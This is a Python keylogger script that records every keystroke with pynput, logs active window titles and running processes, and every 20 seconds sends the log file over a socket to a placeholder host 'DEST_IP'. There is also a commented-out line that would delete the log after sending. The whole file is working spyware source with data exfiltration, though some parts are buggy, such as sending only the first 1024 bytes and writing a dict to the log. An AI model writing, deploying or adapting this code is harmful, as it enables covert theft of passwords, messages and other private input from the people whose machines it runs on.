from pynput.keyboard import Key,Listener
from pygetwindow import getActiveWindow as gw
from psutil import process_iter as pri
import socket
import os
import time

def operation_transfer():
    host = 'DEST_IP'
    port = 1234
    filename = 'logger.txt'

    s = socket.socket()
    s.connect((host,port))
    with open(filename, 'rb') as f:
        data = f.read(1024)
        while not data:
            break
        s.send(data)
    s.close()
    print("File Sent!")
    # os.remove(filename)


def operation_halt(current_time):
    with open('logger.txt','a') as f:
        f.write(f"\n\n{current_time} - {gw().title}\n\nText:\n")

def operation_30(current_time):
    with open('logger.txt','a') as f:
        for proc in pri(['pid','name','username']):
            f.write(proc.info)
        f.write("\n\n")

def on_press(key):
    global last_time
    global record_time
    current_time = time.time()
    diff_time = current_time - last_time
    last_time = current_time
    formatted_time = time.strftime("%H:%M:%S", time.localtime(current_time))
    if diff_time > 10:
        operation_halt(formatted_time)
    if diff_time > 1800:
        operation_30(formatted_time)
    if current_time - record_time > 20:
        operation_transfer()
        record_time = current_time
    if key == Key.backspace:
        with open('logger.txt','r+') as f:
            content = f.read()
            if content:
                f.seek(0)
                f.write(content[:-1])
                f.truncate()
    else:
        with open('logger.txt','a') as l:
            try:
                l.write(key.char)
            except AttributeError:
                if key == Key.space:
                    l.write(" ")
                elif key == Key.shift or key == Key.shift_l or key == Key.shift_r:
                    l.write("")
                else:
                    l.write(f" {key} ")

def on_release(key):
    if key == Key.esc:
        return False

record_time = time.time()
last_time = time.time()
with Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()